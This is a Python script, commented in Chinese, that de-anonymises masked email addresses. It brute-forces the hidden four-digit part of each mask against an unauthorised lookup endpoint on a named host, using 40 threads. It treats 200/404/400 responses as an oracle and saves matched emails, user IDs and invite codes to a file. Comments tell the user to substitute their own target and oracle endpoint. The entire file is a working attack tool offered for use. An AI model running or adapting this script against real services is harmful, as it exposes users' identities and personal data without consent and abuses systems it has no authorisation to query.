#!/usr/bin/env python3
"""掩码邮箱去匿名化：对「前N位 + 固定星号 + 尾段」的掩码，枚举隐藏数字区，
用未授权的精确点查接口（200/404/400 三态）判定命中。"""
import http.client, json, sys, threading, queue, time

HOST = 'rankapi.hctopup.com'          # 换成目标
PATH = '/api/user-report?email='      # 换成三态 oracle
UA   = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120 Safari/537.36'
THREADS = 40

def probe(email):
    for _ in range(2):
        c = http.client.HTTPSConnection(HOST, timeout=12)
        try:
            c.request('GET', PATH + email,
                      headers={'User-Agent': UA, 'Accept': 'application/json'})
            r = c.getresponse(); b = r.read()
            if r.status == 200:
                return 200, json.loads(b)
            if r.status in (400, 404):
                return r.status, None
        except Exception:
            pass
        finally:
            c.close()
        time.sleep(0.2)
    return 'ERR', None

def main(masks):
    q = queue.Queue()
    for m in masks:
        loc, dom = m.split('@')
        pre, _, suf = loc.partition('****')
        # 隐藏区按 4 位数字展开；若为字母/更长，换 string.digits / ascii_letters 组合
        for i in range(10000):
            q.put((m, f'{pre}{i:04d}{suf}@{dom}'))
    total, done, hits = q.qsize(), [0], {}
    lock, t0 = threading.Lock(), time.time()

    def w():
        while True:
            try:
                mask, cand = q.get_nowait()
            except queue.Empty:
                return
            st, data = probe(cand)
            with lock:
                done[0] += 1
                if st == 200 and data:
                    hits[mask] = data
                    print('HIT %s -> %s user_id=%s invite=%s' % (
                        mask, data.get('email'), data.get('user_id'),
                        data.get('invite_code')), flush=True)
                if done[0] % 1000 == 0:
                    print('progress %d/%d hits=%d %.1f%% %.0fs' % (
                        done[0], total, len(hits), 100*done[0]/total,
                        time.time()-t0), flush=True)

    ts = [threading.Thread(target=w, daemon=True) for _ in range(THREADS)]
    [t.start() for t in ts]; [t.join() for t in ts]
    print('DONE %d tested in %.0fs hits=%d' % (total, time.time()-t0, len(hits)))
    json.dump(hits, open('demask_hits.json', 'w'), ensure_ascii=False, indent=1)

if __name__ == '__main__':
    main(sys.argv[1:])